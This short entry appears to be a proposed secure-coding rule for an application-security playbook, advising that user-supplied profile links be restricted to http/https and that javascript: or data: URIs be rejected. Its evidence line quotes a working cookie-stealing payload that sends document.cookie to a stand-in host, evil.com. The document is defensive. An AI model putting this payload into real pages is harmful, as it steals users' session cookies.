# Candidate: javascript: URI Execution
Target: playbooks/technology/software/security/appsec-and-threat-modeling.md
Rule: Sanitize URLs to ensure they use safe protocols (http/https) and explicitly reject `javascript:` or `data:` URIs when binding dynamic data to href attributes.
Source Context: User-provided profile links
Evidence: Clicking a user's website link executed arbitrary JavaScript because the URL was set to `javascript:fetch("evil.com?cookie="+document.cookie)`.
